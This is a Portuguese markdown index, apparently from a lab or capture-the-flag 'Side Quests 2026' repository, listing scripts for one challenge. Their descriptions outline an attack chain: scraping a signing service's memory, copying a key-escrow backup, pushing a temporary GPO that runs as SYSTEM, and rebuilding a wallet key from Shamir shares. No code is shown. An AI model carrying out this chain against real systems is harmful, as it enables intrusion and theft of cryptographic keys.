- [sq10_signer_pager.sh](scripts/sq10_signer_pager.sh) - coleta o fragmento de memória do serviço de assinatura pelo pager.
- [sq10_escrow_sql.py](scripts/sq10_escrow_sql.py) - prepara a leitura do backup no SQL, recupera o fragmento e verifica a limpeza.
- [SQ10-Escrow-OneTime.ps1](scripts/SQ10-Escrow-OneTime.ps1) - localiza e copia o backup do KeyEscrow para leitura temporária pelo SQL.
- [SQ10-Escrow-GPO-Deploy.ps1](scripts/SQ10-Escrow-GPO-Deploy.ps1) - cria a GPO temporária aplicada somente ao computador SQL.
- [SQ10-Escrow-GPO-Cleanup.ps1](scripts/SQ10-Escrow-GPO-Cleanup.ps1) - troca a tarefa da GPO por uma limpeza executada como SYSTEM.
- [SQ10-Escrow-GPO-Rollback.ps1](scripts/SQ10-Escrow-GPO-Rollback.ps1) - restaura o vínculo original e remove a GPO temporária.
- [sq10_shamir_gf256.py](scripts/sq10_shamir_gf256.py) - implementa a interpolação das partes Shamir em GF(256).
- [sq10_reconstruct_wallet.py](scripts/sq10_reconstruct_wallet.py) - reconstrói a chave da carteira a partir de três fragmentos privados.
- [sq10_wallet_post_from_signer.py](scripts/sq10_wallet_post_from_signer.py) - envia a chave à carteira por SSH e salva a resposta em arquivo privado.

[Voltar às Side Quests de 2026](README.md)
